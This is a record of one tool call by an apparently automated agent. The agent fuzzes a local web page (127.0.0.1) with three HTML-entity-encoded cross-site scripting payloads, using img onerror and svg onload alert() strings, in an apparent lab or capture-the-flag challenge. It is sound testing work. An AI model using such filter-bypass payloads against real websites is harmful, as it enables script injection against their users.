# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":3,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["\u0026lt;img src=x onerror=alert(\u0026#39;XSS\u0026#39;)\u0026gt;","\u0026lt;svg onload=alert(\u0026#39;XSS\u0026#39;)\u0026gt;","\u0026lt;img src=x onerror=alert(\u0026quot;XSS\u0026quot;)\u0026gt;"]}},"identifier":"xss_entity_bypass"}
```

